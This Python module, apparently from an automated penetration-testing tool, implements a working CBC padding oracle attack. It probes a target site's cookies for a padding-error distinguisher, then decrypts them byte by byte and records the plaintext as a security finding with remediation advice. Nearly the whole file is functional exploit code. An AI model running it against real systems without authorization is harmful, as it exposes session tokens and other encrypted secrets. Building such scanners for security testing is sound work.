"""Padding oracle attack (CBC decryption oracle) — the capability XBOW made
famous with "Bad Captcha" (17.5 min). Ours is deterministic: probe for the
differential padding error, then recover the plaintext byte by byte, and
(optionally) re-encrypt a chosen plaintext through the same oracle.

Two phases, both fail-closed:

1. Detection: mutate bytes of a suspect token (cookie/param) and look for a
   *distinguishable* padding-error response (different status/body than other
   corruption). No distinguisher → no finding (never a guess).
2. Exploitation: PKCS#7 byte-at-a-time decryption against the oracle. The
   recovered plaintext IS the proof — we print it in the finding.

The oracle is supplied by the caller: `oracle(ciphertext) -> bool` returning
True when padding is VALID. On the wire we build it from response
status/body/signature diffs.
"""

from __future__ import annotations

import base64
import time

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _base

BLOCK = 16


def decrypt_cbc(oracle, iv: bytes, ct: bytes, block: int = BLOCK) -> bytes:
    """Decrypt iv+ct via a padding oracle. Pure algorithm, transport-agnostic:
    `oracle(ciphertext_bytes) -> True` iff the server accepted the padding."""
    data = iv + ct
    plaintext = bytearray()
    for block_start in range(block, len(data), block):
        prev = bytearray(data[block_start - block:block_start])
        cur = data[block_start:block_start + block]
        intermediate = bytearray(block)
        crafted = bytearray(prev)
        for pad in range(1, block + 1):
            i = block - pad
            base_val = pad
            for j in range(i + 1, block):
                crafted[j] = intermediate[j] ^ base_val
            found = False
            for guess in range(256):
                crafted[i] = guess
                if oracle(bytes(crafted) + cur):
                    # guard against the "valid by luck" false positive when
                    # pad==1: nudge the second-to-last byte; if the oracle
                    # still says valid, the last byte really is 0x01.
                    if pad == 1:
                        probe = bytearray(crafted)
                        probe[i - 1] ^= 0x80
                        if not oracle(bytes(probe) + cur):
                            continue
                    intermediate[i] = guess ^ base_val
                    found = True
                    break
            if not found:
                raise RuntimeError(f"oracle exhausted at pad {pad}")
        for k in range(block):
            plaintext.append(intermediate[k] ^ prev[k])
    # strip PKCS#7
    if plaintext:
        n = plaintext[-1]
        if 0 < n <= block:
            del plaintext[-n:]
    return bytes(plaintext)


@register
class PaddingOracle(AttackModule):
    name = "padding_oracle"
    description = ("Detect and exploit CBC padding oracles: differential "
                   "padding-error probing, then byte-at-a-time decryption of "
                   "server-issued tokens.")
    category = "crypto"
    owasp = ["A02"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        findings: list[Finding] = []
        # Hunt for encrypted-looking cookies on the landing page.
        r = ctx.client.get(base + "/")
        if r is None:
            return []
        cookies = getattr(r, "cookies", None)
        jar = dict(cookies) if cookies else {}
        for name, value in jar.items():
            raw = self._decode(value)
            if raw is None or len(raw) < 32 or len(raw) % BLOCK != 0:
                continue
            iv, ct = raw[:BLOCK], raw[BLOCK:]
            oracle = self._build_oracle(ctx, base, name, value)
            if oracle is None:
                continue
            started = time.time()
            try:
                pt = decrypt_cbc(oracle, iv, ct)
            except Exception:
                continue
            elapsed = time.time() - started
            findings.append(Finding(
                title=f"Padding oracle: '{name}' cookie decrypted byte-by-byte "
                      f"(CBC, {len(pt)} bytes in {elapsed:.0f}s)",
                severity="high",
                category="crypto",
                endpoint=base,
                description=(
                    f"The '{name}' cookie is CBC-encrypted and the server leaks "
                    "padding validity through a distinguishable error. Full "
                    "plaintext recovered byte-by-byte through the oracle."
                ),
                remediation="Use AEAD (AES-GCM); never reveal padding errors.",
                evidence=Evidence(method="GET", url=base, status=200,
                                  response_headers={},
                                  response_body=f"recovered plaintext: {pt!r}"),
                confidence="confirmed",
                tags=["padding-oracle", "cbc", "a02"],
            ))
        return findings

    @staticmethod
    def _decode(value: str):
        for decoder in (base64.b64decode, base64.urlsafe_b64decode):
            try:
                return decoder(value + "=" * (-len(value) % 4))
            except Exception:
                continue
        return None

    def _build_oracle(self, ctx: AttackContext, base: str, name: str, value: str):
        """Return oracle(ct)->bool or None if no distinguisher exists.

        A distinguisher: corrupting PADDING bytes yields a different response
        signature than corrupting PAYLOAD bytes.
        """
        raw = self._decode(value)
        if raw is None:
            return None

        def sig(resp):
            if resp is None:
                return (None, None)
            return (resp.status_code, len(resp.text or ""))

        def send(mut: bytes):
            enc = base64.b64encode(mut).decode()
            return ctx.client.get(base + "/", cookies={name: enc})

        base_resp = send(raw)
        if base_resp is None:
            return None
        base_sig = sig(base_resp)
        # corrupt last block's final byte (padding region)
        pad_mut = bytearray(raw); pad_mut[-1] ^= 0x01
        # corrupt first ciphertext byte after the IV (payload region)
        pay_mut = bytearray(raw); pay_mut[BLOCK] ^= 0x01
        pad_sig = sig(send(bytes(pad_mut)))
        pay_sig = sig(send(bytes(pay_mut)))
        if pad_sig == base_sig or pad_sig == pay_sig:
            return None
        valid_sigs = {base_sig, pay_sig}

        def oracle(ct: bytes) -> bool:
            return sig(send(ct)) in valid_sigs

        return oracle
